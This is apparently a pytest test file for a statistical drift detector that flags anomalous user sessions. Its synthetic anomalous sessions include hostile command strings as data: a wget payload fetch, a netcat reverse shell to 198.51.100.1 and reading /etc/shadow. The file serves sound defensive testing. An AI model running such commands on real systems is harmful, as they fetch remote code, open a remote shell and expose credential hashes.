"""
Tests for the statistical drift detection module.

Drift testing strategy:
- Inject known distribution shifts and assert they are detected
- Confirm identical distributions produce no false drift alerts
- Validate output schema regardless of drift verdict
- Test edge cases: minimum sample sizes, threshold boundaries

The KS test is sensitive to sample size — with very few samples it will
miss real drift (low power). Tests use synthetic sessions with enough
samples and large enough shifts to produce reliable detections.
"""

import pytest
import numpy as np

from src.drift.detector import DriftDetector, DriftReport, FeatureDriftResult


# ---------------------------------------------------------------------------
# Synthetic session generators
# ---------------------------------------------------------------------------

def make_normal_sessions(n: int, seed: int = 0) -> list:
    """Generate n sessions resembling normal low-risk activity."""
    rng = np.random.RandomState(seed)
    sessions = []
    for i in range(n):
        sessions.append({
            "session_id": f"ref-{i}",
            "user_id": "user@corp.io",
            "role": "engineer",
            "timestamp": "2025-01-01T09:00:00Z",
            "duration_seconds": int(rng.uniform(60, 600)),
            "commands": ["ls", "df -h", "uptime"][:rng.randint(1, 4)],
            "files_accessed": [],
            "bytes_transferred": int(rng.uniform(1000, 20000)),
            "destination_ip": "10.0.0.1",
            "privilege_escalations": 0,
            "failed_auth_attempts": 0,
            "label": "normal",
        })
    return sessions


def make_drifted_sessions(n: int, seed: int = 99) -> list:
    """
    Generate n sessions with significantly shifted feature distributions.

    Shifts applied vs. normal sessions:
    - bytes_transferred: 10x higher (exfiltration-scale transfers now common)
    - duration_seconds: 5x longer (sessions now run for hours)
    - failed_auth_attempts: 3–10 (previously always 0)
    - privilege_escalations: 2–5 (previously always 0)
    """
    rng = np.random.RandomState(seed)
    sessions = []
    for i in range(n):
        sessions.append({
            "session_id": f"cur-{i}",
            "user_id": "user@corp.io",
            "role": "engineer",
            "timestamp": "2025-06-01T09:00:00Z",
            "duration_seconds": int(rng.uniform(3000, 10000)),
            "commands": [
                "wget http://198.51.100.1/payload",
                "nc -e /bin/bash 198.51.100.1 4444",
                "cat /etc/shadow",
            ][:rng.randint(1, 4)],
            "files_accessed": ["/etc/shadow", "/etc/passwd"][:rng.randint(1, 3)],
            "bytes_transferred": int(rng.uniform(5000000, 50000000)),
            "destination_ip": "198.51.100.1",
            "privilege_escalations": int(rng.randint(2, 6)),
            "failed_auth_attempts": int(rng.randint(3, 11)),
            "label": "anomalous",
        })
    return sessions


# ===========================================================================
# DriftDetector lifecycle
# ===========================================================================

@pytest.mark.drift
class TestDriftDetectorLifecycle:

    def test_compare_before_fit_raises(self):
        detector = DriftDetector()
        with pytest.raises(RuntimeError, match="fit"):
            detector.compare(make_normal_sessions(10))

    def test_fit_with_too_few_sessions_raises(self):
        with pytest.raises(ValueError):
            DriftDetector().fit(make_normal_sessions(3))

    def test_compare_with_too_few_sessions_raises(self):
        detector = DriftDetector().fit(make_normal_sessions(20))
        with pytest.raises(ValueError):
            detector.compare(make_normal_sessions(1))

    def test_invalid_drift_threshold_raises(self):
        with pytest.raises(ValueError, match="drift_threshold"):
            DriftDetector(drift_threshold=0.0)

    def test_is_fitted_state(self):
        d = DriftDetector()
        assert not d.is_fitted
        d.fit(make_normal_sessions(20))
        assert d.is_fitted

    def test_fit_compare_convenience(self):
        ref = make_normal_sessions(30)
        cur = make_normal_sessions(30, seed=1)
        report = DriftDetector().fit_compare(ref, cur)
        assert isinstance(report, DriftReport)


# ===========================================================================
# Drift report schema
# ===========================================================================

@pytest.mark.drift
class TestDriftReportSchema:

    def test_report_has_one_result_per_feature(self):
        from src.pipeline.feature_extractor import SessionFeatures
        ref = make_normal_sessions(30)
        cur = make_normal_sessions(30, seed=2)
        report = DriftDetector().fit_compare(ref, cur)
        assert len(report.feature_results) == len(SessionFeatures.feature_names())

    def test_each_result_has_correct_types(self):
        ref = make_normal_sessions(30)
        cur = make_normal_sessions(30, seed=3)
        report = DriftDetector().fit_compare(ref, cur)
        for r in report.feature_results:
            assert isinstance(r, FeatureDriftResult)
            assert isinstance(r.feature_name, str)
            assert isinstance(r.ks_statistic, float)
            assert isinstance(r.p_value, float)
            assert isinstance(r.drifted, bool)
            assert 0.0 <= r.ks_statistic <= 1.0
            assert 0.0 <= r.p_value <= 1.0

    def test_drift_score_is_fraction(self):
        ref = make_normal_sessions(30)
        cur = make_normal_sessions(30, seed=4)
        report = DriftDetector().fit_compare(ref, cur)
        assert 0.0 <= report.drift_score <= 1.0

    def test_to_dict_has_required_keys(self):
        ref = make_normal_sessions(30)
        cur = make_normal_sessions(30, seed=5)
        report = DriftDetector().fit_compare(ref, cur)
        d = report.to_dict()
        for key in ("dataset_drifted", "drift_score", "drifted_feature_count",
                    "total_feature_count", "drifted_features", "feature_results"):
            assert key in d

    def test_feature_result_mean_shift_is_non_negative(self):
        ref = make_normal_sessions(30)
        cur = make_drifted_sessions(30)
        report = DriftDetector().fit_compare(ref, cur)
        for r in report.feature_results:
            assert r.mean_shift >= 0.0


# ===========================================================================
# Drift detection — behavioral correctness
# ===========================================================================

@pytest.mark.drift
class TestDriftDetectionBehavior:

    def test_identical_distribution_does_not_drift(self):
        """
        When reference and current data are drawn from the same distribution,
        the dataset should not be flagged as drifted.
        """
        ref = make_normal_sessions(50, seed=0)
        cur = make_normal_sessions(50, seed=1)
        report = DriftDetector(drift_threshold=0.3).fit_compare(ref, cur)
        assert not report.dataset_drifted, (
            f"False drift alarm: {report.drifted_features} flagged "
            f"(drift_score={report.drift_score:.2f})"
        )

    def test_heavily_shifted_distribution_is_detected(self):
        """
        When current sessions have dramatically different feature values
        (10x bytes, 5x duration, high failed_auth and privilege_escalations),
        dataset drift must be detected.
        """
        ref = make_normal_sessions(50, seed=0)
        cur = make_drifted_sessions(50, seed=0)
        report = DriftDetector(drift_threshold=0.3).fit_compare(ref, cur)
        assert report.dataset_drifted, (
            f"Drift not detected: drift_score={report.drift_score:.2f}, "
            f"drifted_features={report.drifted_features}"
        )

    def test_drifted_features_list_matches_per_feature_flags(self):
        ref = make_normal_sessions(40)
        cur = make_drifted_sessions(40)
        report = DriftDetector().fit_compare(ref, cur)
        expected = {r.feature_name for r in report.feature_results if r.drifted}
        assert set(report.drifted_features) == expected

    def test_high_shift_features_have_higher_ks_statistic(self):
        """
        Features with the largest absolute mean shift should tend to have
        higher KS statistics than stable features.
        """
        ref = make_normal_sessions(60, seed=0)
        cur = make_drifted_sessions(60, seed=0)
        report = DriftDetector().fit_compare(ref, cur)

        # bytes_transferred and duration_seconds have the largest injected shifts
        high_shift = {r.feature_name: r.ks_statistic for r in report.feature_results
                      if r.feature_name in ("bytes_transferred", "bytes_per_second",
                                            "duration_seconds")}
        low_shift = {r.feature_name: r.ks_statistic for r in report.feature_results
                     if r.feature_name in ("command_count",)}

        if high_shift and low_shift:
            assert max(high_shift.values()) > min(low_shift.values()), (
                "Expected high-shift features to have larger KS statistic"
            )

    def test_strict_threshold_flags_more_drift(self):
        """
        A lower drift_threshold (stricter) should flag the dataset as drifted
        earlier than a higher threshold on the same data.
        """
        ref = make_normal_sessions(40, seed=0)
        cur = make_normal_sessions(40, seed=10)  # mild natural variation

        report_strict = DriftDetector(drift_threshold=0.1).fit_compare(ref, cur)
        report_lenient = DriftDetector(drift_threshold=0.9).fit_compare(ref, cur)

        # strict threshold should flag at least as many (or more) features as lenient
        assert report_strict.drift_score >= report_lenient.drift_score or (
            not report_lenient.dataset_drifted
        )

    def test_drift_score_consistent_with_drifted_features(self):
        from src.pipeline.feature_extractor import SessionFeatures
        ref = make_normal_sessions(40)
        cur = make_drifted_sessions(40)
        report = DriftDetector().fit_compare(ref, cur)

        expected_score = len(report.drifted_features) / len(SessionFeatures.feature_names())
        assert report.drift_score == pytest.approx(expected_score)
